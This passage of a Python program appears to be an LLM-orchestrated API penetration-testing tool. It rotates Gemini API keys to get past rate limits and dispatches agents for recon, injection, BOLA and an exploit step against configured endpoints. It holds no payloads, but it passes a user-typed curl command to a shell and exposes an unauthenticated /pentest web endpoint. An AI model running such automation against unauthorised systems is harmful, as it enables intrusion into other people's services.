        prompt = f"Optimize this prompt for token efficiency while preserving meaning: {original_prompt}. Shorten, remove redundancy, use concise language. Return optimized prompt."
        res = await self.chat.send_message(prompt, skip_optimize=True)
        optimized = res.get('response', original_prompt)
        return optimized

# ---------------- GeminiChat (rotating pool) ----------------
class GeminiChat:
    def __init__(self, api_key=None, key_manager=KEY_MANAGER, model="gemini-1.5-flash"):
        self.key_manager = key_manager
        # Fallback only if no manager is available
        self.api_key = api_key or CONFIG.get("default_gemini_key") or os.getenv("GEMINI_API_KEY")
        self.model = model

    async def send_message(self, prompt, retries=5, skip_optimize=False):
        optimized_prompt = prompt
        if not skip_optimize:
            optimizer = TokenOptimizerAgent([], {}, self)
            optimized_prompt = await optimizer.run(None, prompt)
        if RUNTIME.get("TRACE_LLM"):
            logger.log("TRACE", "[LLM] Optimized prompt ↓\n" + 
                      (optimized_prompt if isinstance(optimized_prompt, str) else json.dumps(optimized_prompt, indent=2)))

        backoff = 2.0
        for _ in range(retries):
            if self.key_manager:
                key, wait = await self.key_manager.acquire_key(self.model)
                if wait > 0:
                    await asyncio.sleep(wait)
                active_key = key
            else:
                active_key = self.api_key

            try:
                async with LLM_SEMAPHORE:
                    async with aiohttp.ClientSession() as sess:
                        headers = {'x-goog-api-key': active_key, 'Content-Type': 'application/json'}
                        payload = {"contents": [{"parts": [{"text": optimized_prompt}]}]}
                        resp = await sess.post(GEMINI_API_URL, json=payload, headers=headers)
                        body_txt = await resp.text()
                        logger.info(f"Gemini status={resp.status}")

                        if resp.status == 200:
                            data = json.loads(body_txt)
                            text = data["candidates"][0]["content"]["parts"][0]["text"]
                            if RUNTIME.get("TRACE_LLM"):
                                logger.log("TRACE", "[LLM] Raw model text ↓" + text[:20000])
                            if text.strip().startswith("```json"):
                                text = text.strip()[7:-3]
                            try:
                                out = json.loads(text)
                            except Exception:
                                out = {"response": text}
                            if self.key_manager:
                                self.key_manager.record_success(active_key)
                            await asyncio.sleep(CONFIG.get('llm_delay_seconds', 5))
                            return out

                        # Parse structured error (429/401/403 etc.)
                        try:
                            err = json.loads(body_txt).get("error", {})
                        except Exception:
                            err = {}

                        if resp.status in (401, 403) and self.key_manager:
                            self.key_manager.mark_invalid(active_key)
                            await asyncio.sleep(0.5)
                            continue

                        if resp.status == 429 and self.key_manager:
                            is_daily = False
                            retry_after = None
                            for d in err.get("details", []):
                                t = d.get("@type","")
                                if t.endswith("RetryInfo"):
                                    raw = d.get("retryDelay")
                                    if isinstance(raw, str) and raw.endswith("s"):
                                        try: retry_after = float(raw[:-1])
                                        except Exception: pass
                                if t.endswith("QuotaFailure"):
                                    for v in d.get("violations", []):
                                        if "GenerateRequestsPerDayPerProjectPerModel-FreeTier" in v.get("quotaId",""):
                                            is_daily = True
                            self.key_manager.mark_rate_limited(active_key, retry_after_seconds=retry_after, is_daily=is_daily)
                            await asyncio.sleep(retry_after or min(8.0, backoff))
                            backoff = min(backoff*2, 60.0)
                            continue

                        if 500 <= resp.status < 600:
                            await asyncio.sleep(min(8.0, backoff))
                            backoff = min(backoff*2, 60.0)
                            continue

                        await asyncio.sleep(1.0)  # rotate for other 4xx

            except Exception as e:
                logger.error(f"Gemini exception: {e}")
                await asyncio.sleep(min(8.0, backoff))
                backoff = min(backoff*2, 60.0)

        raise Exception("Gemini failure after retries")

# ---------------- Learning helpers ----------------
async def learn_from_history(history, chat):
    if len(history) > 3:
        successful = [h for h in history if 'vuln' in json.dumps(h).lower() or 'success' in json.dumps(h).lower()]
        if successful:
            prompt = f"Analyze history: {json.dumps(history[:5], default=str)}. Suggest optimizations for agents and prompts. Return JSON: {{\"optimized_prompt\": \"new prompt\"}}"
            optimizations = await chat.send_message(prompt)
            return optimizations.get('optimized_prompt', "Optimized prompt based on success")
    return "Default prompt: Perform comprehensive API pentest for OWASP Top 10, focus on high-severity issues."

# ---------------- State I/O ----------------
STATE_FILE = 'pentest_state.json'
def save_state(observations):
    with open(STATE_FILE, 'w') as f:
        json.dump(observations, f, indent=2, default=str)

def load_state():
    if os.path.exists(STATE_FILE):
        with open(STATE_FILE, 'r') as f:
            return json.load(f)
    return None

# ---------------- Orchestrator ----------------
async def pentest(endpoints, dry_run=False, auth_tokens=None, testing_type='blackbox', scope='Collections'):
    # Build chats (all draw from the rotating pool)
    default_chat = GeminiChat(CONFIG.get('agent_keys', {}).get('default'))
    agent_names = [
        "recon","strategy_builder","switching","error_solving","web_search",
        "auth_tamper","broken_auth","excessive_data","rate_limiting",
        "bfla","mass_assignment","security_misconfig","injection",
        "improper_assets","logging","business_logic","bola","exploit",
        "validation","report","thinking_agent","reasoning_agent","tool_cmd_generator",
        "payload_selector","token_optimizer","schema_mapper"
    ]
    chats = {name: GeminiChat(CONFIG.get('agent_keys', {}).get(name)) for name in agent_names}
    chat = default_chat

    state = load_state()
    if state:
        observations = state
        print("Resuming from saved state.")
    else:
        observations = {
            'history': [],
            'testing_type': testing_type,
            'scope': scope,
            'strategies': {},
            'executed_agents': [],
            'executed_test_cases': {}
        }

    agent_descriptions = {
        "recon": "Performs reconnaissance on the target API, gathering information like directories and technologies.",
        "strategy_builder": "Builds testing strategies based on recon data.",
        "switching": "Decides the next agent to run based on current observations and progress.",
        "error_solving": "Analyzes errors and suggests fixes or retries.",
        "web_search": "Searches the web for additional knowledge on vulnerabilities or techniques.",
        "auth_tamper": "Tests for authentication tampering vulnerabilities.",
        "broken_auth": "Tests for broken authentication issues.",
        "excessive_data": "Checks for excessive data exposure in responses.",
        "rate_limiting": "Tests for lack of rate limiting.",
        "bfla": "Tests for broken function level authorization.",
        "mass_assignment": "Tests for mass assignment vulnerabilities.",
        "security_misconfig": "Checks for security misconfigurations.",
        "injection": "Tests for injection vulnerabilities like SQLi.",
        "improper_assets": "Checks for improper asset management.",
        "logging": "Tests for unsafe log consumption.",
        "business_logic": "Tests business logic flaws.",
        "bola": "Tests for broken object level authorization (IDOR).",
        "exploit": "Attempts to exploit identified vulnerabilities.",
        "validation": "Validates findings and suggests mitigations.",
        "report": "Generates the final report.",
        "thinking_agent": "Generates new advanced payloads based on observations.",
        "reasoning_agent": "Refines strategies and payloads based on results.",
        "tool_cmd_generator": "Generates commands for external tools.",
        "payload_selector": "Selects and modifies payloads.",
        "token_optimizer": "Optimizes prompts for token efficiency.",
        "schema_mapper": "Discovers API schema to guide injection points."
    }

    # First-touch: capture baselines + AI analysis
    initial_responses = observations.get('initial_responses', {})
    for ep in endpoints:
        url = ep['url']
        if url in initial_responses:
            continue
        method = ep.get('method', 'GET')
        body = ep.get('body')
        headers = ep.get('headers', {}) if ep.get('headers') else {}
        print(f"Triggering initial request to {url}")
        resp = await send_http_request(url, method, body, headers)
        initial_responses[url] = resp
        await save_baseline(ep, resp)
        print(f"Initial response from {url}: Status {resp.get('status')}, Content: {str(resp.get('content',''))[:200]}...")
        analysis_prompt = (
            f"Analyze API response: {json.dumps(resp, default=str)}. "
            f"Identify potential OWASP API Top 10 vulnerabilities (e.g., sensitive data exposure, broken auth). "
            f"Suggest test cases and payloads. Return JSON: "
            f"{{\"potential_vulns\": [\"vuln1\", ...], \"test_cases\": {{ \"vuln1\": [\"case1\", ...] }}}} "
        )
        analysis = await chat.send_message(analysis_prompt)
        observations.setdefault('initial_analysis', {})
        observations['initial_analysis'][url] = analysis
        save_state(observations)
    observations['initial_responses'] = initial_responses

    # Kick off initial agents
    async with aiohttp.ClientSession() as session:
        if 'recon' not in observations['executed_agents']:
            print("Running initial recon agent...")
            _ = chats["recon"]  # ensure chat exists
            await ReconAgent(endpoints, observations, chats["recon"], auth_tokens).run(session)
            observations['executed_agents'].append('recon')
            save_state(observations)

        if 'strategy_builder' not in observations['executed_agents']:
            print("Running initial strategy builder agent...")
            await StrategyBuilderAgent(endpoints, observations, chats["strategy_builder"], auth_tokens).run(session)
            observations['executed_agents'].append('strategy_builder')
            save_state(observations)

        agents = {
            "recon": ReconAgent(endpoints, observations, chats["recon"], auth_tokens),
            "strategy_builder": StrategyBuilderAgent(endpoints, observations, chats["strategy_builder"], auth_tokens),
            "switching": SwitchingAgent(endpoints, observations, chats["switching"], auth_tokens),
            "error_solving": ErrorSolvingAgent(endpoints, observations, chats["error_solving"], auth_tokens),
            "web_search": WebSearchAgent(endpoints, observations, chats["web_search"], auth_tokens),
            "auth_tamper": AuthTamperAgent(endpoints, observations, chats["auth_tamper"], auth_tokens),
            "broken_auth": BrokenAuthAgent(endpoints, observations, chats["broken_auth"], auth_tokens),
            "excessive_data": ExcessiveDataAgent(endpoints, observations, chats["excessive_data"], auth_tokens),
            "rate_limiting": RateLimitingAgent(endpoints, observations, chats["rate_limiting"], auth_tokens),
            "bfla": BflaAgent(endpoints, observations, chats["bfla"], auth_tokens),
            "mass_assignment": MassAssignmentAgent(endpoints, observations, chats["mass_assignment"], auth_tokens),
            "security_misconfig": SecurityMisconfigAgent(endpoints, observations, chats["security_misconfig"], auth_tokens),
            "injection": InjectionAgent(endpoints, observations, chats["injection"], auth_tokens),
            "improper_assets": ImproperAssetsAgent(endpoints, observations, chats["improper_assets"], auth_tokens),
            "logging": LoggingAgent(endpoints, observations, chats["logging"], auth_tokens),
            "business_logic": BusinessLogicAgent(endpoints, observations, chats["business_logic"], auth_tokens),
            "bola": BolaAgent(endpoints, observations, chats["bola"], auth_tokens),
            "exploit": ExploitAgent(endpoints, observations, chats["exploit"], auth_tokens),
            "validation": ValidationAgent(endpoints, observations, chats["validation"], auth_tokens),
            "report": ReportAgent(endpoints, observations, chats["report"], auth_tokens),
            "thinking_agent": ThinkingAgent(endpoints, observations, chats["thinking_agent"], auth_tokens),
            "reasoning_agent": ReasoningAgent(endpoints, observations, chats["reasoning_agent"], auth_tokens),
            "tool_cmd_generator": ToolCmdGeneratorAgent(endpoints, observations, chats["tool_cmd_generator"], auth_tokens),
            "payload_selector": PayloadSelectorAgent(endpoints, observations, chats["payload_selector"], auth_tokens),
            "token_optimizer": TokenOptimizerAgent(endpoints, observations, chats["token_optimizer"], auth_tokens),
            "schema_mapper": SchemaMapperAgent(endpoints, observations, chats["schema_mapper"], auth_tokens),
        }

        current_agent = "switching"
        for _ in range(int(CONFIG.get('max_iterations', 20))):
            refined_prompt = await learn_from_history(observations['history'], chat)

            if observations['history'] and 'error' in json.dumps(observations['history'][-1]).lower():
                print("Detected error, running error_solving agent...")
                await agents["error_solving"].run(session)

            if 'stuck' in json.dumps(observations):
                print("Detected stuck state, running web_search agent...")
                await agents["web_search"].run(session)

            print("Running switching agent to decide next step...")
            decision = await agents["switching"].run(session)
            if isinstance(decision, dict):
                next_agent = decision.get("next_agent", "validation")
                reason = decision.get("reason")
            else:
                next_agent, reason = decision, None

            if next_agent not in agents:
                prompt = (
                    f"{refined_prompt} Testing type: {testing_type}. "
                    f"Endpoints: {json.dumps([e['url'] for e in endpoints])}. "
                    f"Observations: {json.dumps(observations, default=str)}. "
                    f"Generate next actions and choose next_agent from {list(agents.keys())}."
                )
                analysis = await chat.send_message(prompt)
                next_agent = analysis.get('next_agent', 'report')
                reason = analysis.get('reason')

            if next_agent not in agents:
                next_agent = "validation"

            # log immediately upon identification
            try:
                _ts = datetime.now().isoformat()
                with open('all_observations.json', 'a') as f:
                    json.dump({"selected_agent": {"ts": _ts, "agent": next_agent, "reason": reason}},
                              f, indent=2, default=str)
                    f.write('\n')
            except Exception as e:
                logger.error(f"Failed appending selected agent to all_observations.json: {e}")

            print(f"Next agent selected: {next_agent}")
            print(f"Description: {agent_descriptions.get(next_agent, 'No description available')}")
            agent = agents[next_agent]
            results = await agent.run(session)

            observations['history'].append({next_agent: results})
            observations['executed_agents'].append(next_agent)

            timestamp = datetime.now().isoformat()
            with open(f'observations_{next_agent}_{timestamp}.json', 'w') as f:
                json.dump(observations, f, indent=2, default=str)

            with open('all_observations.json', 'a') as f:
                json.dump({next_agent: results}, f, indent=2, default=str)
                f.write('\n')

            save_state(observations)
            current_agent = next_agent

            if dry_run and current_agent == "exploit":
                logger.info("Dry run: Skipping exploit")
                continue

            if current_agent == "report":
                break

    # Aggregate outputs
    if 'endpoint_vulns' in observations:
        with open('EndpointVuls.json', 'w') as f:
            json.dump(observations['endpoint_vulns'], f, indent=2, default=str)

    if 'business_logic_exploits' in observations:
        with open('BusinessLogicExploits.json', 'w') as f:
            json.dump(observations['business_logic_exploits'], f, indent=2, default=str)

    return observations.get('report', "Report not generated yet")

# ---------------- Reporting ----------------
def generate_report(observations, history):
    template_str = CONFIG.get('report_template', """
    <html>
    <body>
    <h1>API Pentest Report - Type: {{ observations.testing_type }}</h1>
    <h2>Observations:</h2>
    <pre>{{ observations | tojson(indent=2) }}</pre>
    <h2>History:</h2>
    <pre>{{ history | tojson(indent=2) }}</pre>
    </body>
    </html>
    """)
    template = Template(template_str)
    html_content = template.render(observations=observations, history=history)
    with open('report.html', 'w') as f:
        f.write(html_content)
    return "Report generated: report.html"

# ---------------- Collections loader ----------------
def load_endpoints():
    try:
        with open('Collections.json', 'r') as f:
            data = json.load(f)
            if 'item' in data:
                endpoints = []
                for item in data['item']:
                    if 'request' in item:
                        req = item['request']
                        endpoint = {
                            'method': req['method'],
                            'url': req['url']['raw'] if isinstance(req['url'], dict) else req['url'],
                            'headers': {h['key']: h['value'] for h in req.get('header', []) if h.get('active', True)},
                            'body': json.loads(req['body']['raw']) if 'body' in req and isinstance(req['body'], dict) and 'raw' in req['body'] else None
                        }
                        endpoints.append(endpoint)
                return endpoints
            elif 'requests' in data:
                endpoints = []
                for req in data['requests']:
                    url = req['endpoint']
                    if 'params' in req:
                        params_str = '&'.join([p['key'] + '=' + urllib.parse.quote(p['value']) for p in req['params'] if p.get('active', True)])
                        if params_str:
                            url += '?' + params_str
                    endpoint = {
                        'method': req['method'],
                        'url': url,
                        'headers': {h['key']: h['value'] for h in req.get('headers', []) if h.get('active', True)},
                        'body': req.get('body', {}).get('body')
                    }
                    endpoints.append(endpoint)
                return endpoints
            else:
                # Raw list format
                return data
    except Exception as e:
        logger.error(f"Failed to load Collections.json: {e}")
        return []

# ---------------- CLI / API ----------------
@click.command()
@click.option('--testing-type', 'testing_type', default='blackbox', type=click.Choice(['blackbox', 'greybox']))
@click.option('--dry-run', is_flag=True, default=False)
@click.option('--scope', default='Collections', type=click.Choice(['Collections', 'Full']))
@click.option('--verbose', is_flag=True, help='Pretty console stream; turns on DEBUG to stdout')
@click.option('--log-level', 'log_level', default='INFO', type=click.Choice(['TRACE','DEBUG','INFO','WARNING','ERROR','CRITICAL']))
@click.option('--trace-llm', is_flag=True, help='Show optimized prompts and raw model text')
@click.option('--trace-http', is_flag=True, help='Show Equivalent curl and response meta')
def cli_pentest(testing_type, dry_run, scope, verbose, log_level, trace_llm, trace_http):
    RUNTIME["TRACE_LLM"] = bool(trace_llm)
    RUNTIME["TRACE_HTTP"] = bool(trace_http)
    setup_logging(verbose=bool(verbose), log_level=log_level, force_trace=(trace_llm or trace_http))
    endpoints = load_endpoints()
    if not endpoints:
        print("No endpoints loaded from Collections.json")
        return
    auth_tokens = {}
    if testing_type == 'blackbox':
        auth_tokens = {'blackbox': None}
    else:  # greybox
        num_priv = click.prompt('Number of privileges', type=int)
        privileges = []
        for i in range(num_priv):
            priv = click.prompt(f'Privilege {i+1} name')
            privileges.append(priv)
        for priv in privileges:
            curl_cmd = click.prompt(f'Curl command to generate auth token for {priv}')
            result = subprocess.run(curl_cmd, shell=True, capture_output=True, text=True)
            if result.returncode != 0:
                print(f"Error executing curl for {priv}: {result.stderr}")
                continue
            try:
                token_data = json.loads(result.stdout)
                token = token_data.get('access_token') or token_data.get('token') or token_data.get('id_token')
                if token:
                    auth_tokens[priv] = token
                else:
                    print(f"No token found in response for {priv}")
            except json.JSONDecodeError:
                print(f"Non-JSON response for {priv}: {result.stdout}")
    asyncio.run(pentest(endpoints, dry_run, auth_tokens, testing_type, scope))

app = FastAPI()
@app.get("/pentest")
async def api_pentest(
    testing_type: str = Query('blackbox'),
    dry_run: bool = False,
    scope: str = Query('Collections'),
    verbose: int = Query(0, description="1 to enable pretty console stream"),
    log_level: str = Query('INFO', description="TRACE/DEBUG/INFO/WARNING/ERROR/CRITICAL"),
    trace_llm: int = Query(0, description="1 to show LLM prompts and raw model text"),
    trace_http: int = Query(0, description="1 to show curl and response meta"),
):
    RUNTIME["TRACE_LLM"] = bool(trace_llm)
    RUNTIME["TRACE_HTTP"] = bool(trace_http)
    setup_logging(verbose=bool(verbose), log_level=log_level, force_trace=(bool(trace_llm) or bool(trace_http)))
    endpoints = load_endpoints()
    if not endpoints:
        raise HTTPException(status_code=400, detail="No endpoints loaded from Collections.json")
    auth_tokens = {'blackbox': None} if testing_type == 'blackbox' else {}
    if testing_type == 'greybox':
        raise HTTPException(status_code=400, detail="Greybox testing requires interactive input, not supported in API mode.")
    report = await pentest(endpoints, dry_run, auth_tokens, testing_type, scope)
    return {"success": True, "report": report}

if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == 'web':
        uvicorn.run(app, host="0.0.0.0", port=8000)
    else:
        cli_pentest()
